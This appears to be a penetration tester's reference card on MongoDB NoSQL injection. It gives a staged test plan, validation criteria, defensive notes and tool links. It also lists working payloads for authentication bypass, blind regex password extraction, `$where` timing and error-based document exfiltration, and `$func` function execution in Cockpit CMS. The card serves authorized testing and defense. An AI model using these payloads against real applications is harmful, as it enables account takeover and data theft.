# NoSQL Injection (MongoDB)

`pentesting-web/nosql-injection.md` · **vuln** · [raw HackTricks page](../../../knowledge/raw/pentesting-web/nosql-injection.md)

> Smuggling database operators or server-side JavaScript into NoSQL (MongoDB) queries via array/object parameters lets an attacker bypass authentication, brute-force secrets with regex/comparison oracles, read other collections, trigger error-based document exfiltration, and in some libraries reach function execution/RCE.

## Fire when you see (fingerprints)
- PHP params convertible to arrays: parameter[arrName]=foo (i.e. username[$ne]=1)
- JSON login/search bodies where username/password are objects rather than scalars
- Backends using find()/findOne() with user-controlled selector; Meteor methods forwarding selector to find() (Rocket.Chat listEmojiCustom)
- Mongoose populate({ match: req.query.x }) usage
- GraphQL resolvers forwarding args.filter into collection.find()
- Express with extended body/query parsers accepting bracket syntax; cookie-parser JSON cookies (j:{...})
- $where clauses built by string interpolation; self-hosted Mongo with server-side JS enabled


## Test Plan
> Senior-tester execution order for NoSQL (MongoDB) injection. Each case — *trigger* (precondition/observable to confirm first) · *do* (exact action/payload) · *expect* (the signal that means susceptible) · *→* pass/fail routing · floor note where a rung is dangerous. This plan is the executable overlay; the Detection/Exploitation/Payloads sections below are its reference. The card feeds hypotheses — prove on-target and pass the 8-gate before it is a finding.

**P0 · Precondition & trigger-confirm**
- [P0.1] *do:* locate a param that reaches a Mongo selector — PHP bracket param (`user[x]=`), JSON login/search body with scalar user/pass, GraphQL `filter` arg, or `j:{...}` JSON cookie (Fire-when-you-see) · *expect:* value is object/array-coercible and feeds find()/findOne()/aggregate() · *→* pass: P1 · fail: no Mongo selector reachable, stop.
- [P0.2] controlled accounts only: register your own victim user (known user+pass) as the extraction target; proxy on; baseline the login/search request and pin the true/false oracle (302-vs-200, body length, set-cookie).

**P1 · Surface mapping**
- [P1.1] auth sinks — every login/token/password-reset body where username or password can be coerced to an object.
- [P1.2] filter + server-side-JS sinks — search boxes, list filters, GraphQL `filter`/`match`, Mongoose `populate({match})`; flag any where `$where`/`$function`/mapReduce is reachable or self-hosted Mongo has scripting on.

**P2 · Detection probes**
- [P2.1] *do:* auth-bypass operator `username[$ne]=x&password[$ne]=x` and JSON twin `{"username":{"$ne":null},...}` (Payloads) · *expect:* authenticated with no valid creds — true-oracle fires (302→dashboard, session cookie) · *→* pass: P3 · fail: P2.2.
- [P2.2] *do:* single-var operator swap in a filter param — `[$gt]=` / `[$regex]=.*` / `[$exists]=true` · *expect:* result set widens/changes vs baseline (operator honored) · *→* pass: P3 · fail: P2.3.
- [P2.3] *do:* server-side-JS timing oracle `{"$where":"sleep(2000)||true"}`, ONE shot · *expect:* response ~2s slower than baseline · *→* pass: P3 (JS enabled) · fail: P2.4. *floor:* single low-delay probe only — never loop `sleep` (availability).
- [P2.4] *do:* error-based — inject `$where` with `throw new Error(...)` or a malformed operator · *expect:* leaked Mongo/driver error (`$where`, BSON, CastError) naming the sink · *→* pass: P3 · fail: class not reachable here, stop.

**P3 · Confirmation**
- [P3.1] *do:* deterministic boolean pair on ONE variable against your P0 user — `password[$regex]=^<correct-char>` vs `^<wrong-char>` · *expect:* correct-char returns success-oracle, wrong-char returns fail — a clean, repeatable oracle · *→* pass: P4.

**P4 · Exploitation ladder** (stop each rung at benign proof)
- [P4.1] *do:* auth bypass to a session — `{"username":{"$in":["admin",...]},"password":{"$gt":""}}` (Payloads) in YOUR tenant · *expect:* authenticated session as the chosen user · *→* pass: P4.2. *floor:* land in your own test account, do not browse a real admin's data.
- [P4.2] *do:* blind regex extraction — length via `password[$regex]=.{n}`, then char-by-char `^<known>` (Payloads) against YOUR P0 user · *expect:* reconstruct your own secret char-by-char, proving arbitrary field read · *→* pass: P4.3. *floor:* extract only your own value, only to the point of proof — no harvesting other users.
- [P4.3] *do:* error-based full-document exfil — `$where ... throw new Error(JSON.stringify(this))`, paginate `if(this._id>'<last>')` (Payloads) · *expect:* one full document in the error body · *→* pass: P4.4. *floor:* pull ONE document; if third-party, redact and stop.
- [P4.4] *do:* cross-collection read via `$lookup` — ONLY if the sink uses aggregate() (Exploitation) · *expect:* fields from another collection (e.g. `users`) in results · *→* pass: P5.

**P5 · Escalation & chaining**
- [P5.1] *do:* PHP MongoLite/Cockpit — `{"user":{"$func":"var_dump"}}` (Payloads) · *expect:* arbitrary function executes → RCE · *→* ceiling: RCE; pivot server-side-javascript-injection.md. *floor:* benign function only (`var_dump`/`id`); no destructive calls.
- [P5.2] *do:* ride unauth blind NoSQLi → timing/error oracle → document exfil (Rocket.Chat-style, Escalation) · *expect:* data read with zero auth · *→* chain orm-injection.md, or 9200-pentesting-elasticsearch.md if the search box is Lucene `query_string` (Related).
- [P5.3] *do:* beat a partial sanitizer — `%00` to kill trailing clauses, duplicate-key last-wins, or CVE-2025-23061 `$where` nested under `$or` (Bypasses) · *expect:* payload lands despite the filter · *→* re-enter P3 with the working bypass.

**P6 · Validation (8-gate) & evidence**
- [P6.1] capture baseline req/resp, injected req/resp, the one changed variable, the oracle delta (302/length/timing/error body), and the extracted proof value — raw HTTP + screenshot/HAR. Run the 8-gate. Severity = demonstrated ceiling (auth bypass / data read / RCE), not imagined. Note whether duplicate-key/syntax tricks even apply (string-concat filters only — Notes).

**P7 · Write-back**
- record confirmed / refuted / blocked-by-control (`$`-key stripping, `sanitizeFilter:true`, scripting disabled) with evidence ref to this card's results and engagement memory — refutations are first-class.


## Validator

> Discovery ≠ validation (`methodology/VALIDATORS.md`). The finder proposes; a clean-context validator observes this oracle on a replay. The finder never sets `confirmed` or severity.

- **Oracle (signal = real):** a timing delta on a bounded `$where` sleep (repeated vs baseline) OR an operator-controlled boolean that flips deterministically against a value the operator planted/knows on their OWN test account — `password[$regex]=^<correct>` succeeds vs `^<wrong>` fails, repeated — never a read of the real users collection.
- **Success shapes:** auth-bypass boolean (`[$ne]`/`[$gt]`/`[$regex]=.*`/`[$exists]=true`, JSON `{"$ne":null}` / `{"$gt":undefined}`) → 302/session with no valid creds; regex char-oracle (`^m`→`^md`→`^mdp`, `.{n}` length) → row-count/length/302 delta; server-side-JS `$where` sleep timing (`sleep(2000)||true`, one bounded shot); error-based `throw new Error(JSON.stringify(this))` → Mongo/driver error (`$where`, BSON, CastError) naming the sink; `$func` (MongoLite/Cockpit) → benign function echo = RCE reachability; `$lookup` cross-collection ONLY when `aggregate()` is the sink. A sink that strips `$`-keys / enforces `sanitizeFilter` and blocks every shape is a true negative.
- **Benign proof (floor):** your own planted test user as the extraction target; flip the oracle on a KNOWN prefix of your OWN secret and stop at proof — no harvesting other users; one bounded sleep, never loop (availability); one document for the error-based rung, redact; `$func` benign only (`var_dump`/`id`).
- **Severity:** set by the oracle from demonstrated reach via `methodology/SEVERITY-RUBRIC.md` (precondition recorded separately from impact). Anchor: auth-bypass to a session or `$func`→RCE = Critical; proven cross-document/cross-collection read = High; bare boolean/timing with no data path = Medium.
- **Fallback:** clean deterministic oracle (known-own-value boolean flip + bounded timing delta).

**Dedup:** per-input · key = host + route-template + the injected selector param (login / filter / `$where` sink) — each its own fix (`methodology/FINDING-LIFECYCLE.md §4`)


## Detection
- Auth bypass probes: username[$ne]=toto&password[$ne]=toto ; {"username":{"$ne":null},"password":{"$ne":null}}
- Operator tests via array params [$ne]/[$gt]/[$regex]/[$exists]
- Length discovery: password[$regex]=.{1}, .{3} ...
- Timing oracle: {"$where":"sleep(2000)||true"} or ';sleep(5000);'
- Error-based: inject throw new Error(JSON.stringify(this)) in $where if app leaks DB errors
- Use wordlist (cr0hn mongodb_nosqli.txt) and nosqli tools


## Exploitation
- Auth bypass with $ne/$gt/$regex/$exists on username+password
- $where tautology (server-side JS): admin' || 'a'=='a , ' || 1==1// , ' || 1==1%00
- Regex data extraction char-by-char: password[$regex]=^m , ^md , ^mdp ; or this.password.match(/^a.*$/)
- $lookup aggregation to read a different collection (only when aggregate() used, not find/findOne)
- Error-based full-document exfil via $where throw new Error(JSON.stringify(this)); paginate with if(this._id > '<last>')
- PHP $func operator in MongoLite (Cockpit CMS) -> arbitrary function execution: {"user":{"$func":"var_dump"}}
- Beating pre/post conditions: truthy kill clauses ' || 1 || 'x ; last-key-wins duplicate-key override in string-concatenated JSON filters
- Elasticsearch/OpenSearch Lucene query_string injection in search boxes


## Escalation
- Unauthenticated blind NoSQLi -> timing oracle -> document exfiltration (Rocket.Chat CVE-2023-28359)
- Mongoose populate().match $where injection -> search injection (CVE-2024-53900 top-level; CVE-2025-23061 $where nested under $or bypass)
- $func / server-side JS -> RCE (Cockpit CMS)


## Bypasses
- Null-byte terminators %00 to kill trailing clauses: ' || 1==1%00
- Duplicate-key last-key-wins override on permissive JSON parsers when filter assembled by string concat
- Case-insensitive default LIKE/regex handled by crafting regex anchors; .* wildcards
- CVE-2025-23061 nested $where under $or to bypass the CVE-2024-53900 fix


## Payloads
```
username[$ne]=1&password[$ne]=1
{"username":{"$ne":null},"password":{"$ne":null}}
username[$ne]=toto&password[$regex]=^mdp
admin' || 'a'=='a   /   ' || 1==1%00
{"$where":"this.username='bob' && this.password=='pwd'; throw new Error(JSON.stringify(this));"}
{"user":{"$func":"var_dump"}}
$lookup from:users pipeline $match password $regex ^.*
{"username":{"$in":["admin","4dm1n","root","administrator"]},"password":{"$gt":""}}
```


## Tools
- github.com/an0nlk/Nosql-MongoDB-injection-username-password-enumeration
- github.com/C4l1b4n/NoSQL-Attack-Suite
- github.com/ImKKingshuk/StealthNoSQL
- github.com/Charlie-belmer/nosqli
- cr0hn/nosqlinjection_wordlists (mongodb_nosqli.txt)


## Notes
- Duplicate-key and syntax tricks only apply when the app assembles the filter as a STRING first; they do NOT apply to end-to-end structured objects
- Defense: strip/reject keys starting with $ (sanitize req.body/query/params), disable server-side JS (--noscripting), prefer $expr/typed builders over $where, validate scalars with Joi/Ajv/Zod, allow-list GraphQL filter operators
- Blind extraction scripts provided for both JSON and PHP-array (password[$regex]) login forms using 302 redirect as the true oracle


## Diagrams to review (not in text)
- `../images/image (933).png` — Cockpit CMS screenshot (cockpit_auth_check) demonstrating the {"$func":"var_dump"} NoSQL injection reaching arbitrary PHP function execution via MongoLite — open to see the exact request and the var_dump output confirming function execution
  https://raw.githubusercontent.com/HackTricks-wiki/hacktricks/master/src/images/image (933).png


## Related
- server-side-javascript-injection.md
- 9200-pentesting-elasticsearch.md
- orm-injection.md
- sql-injection

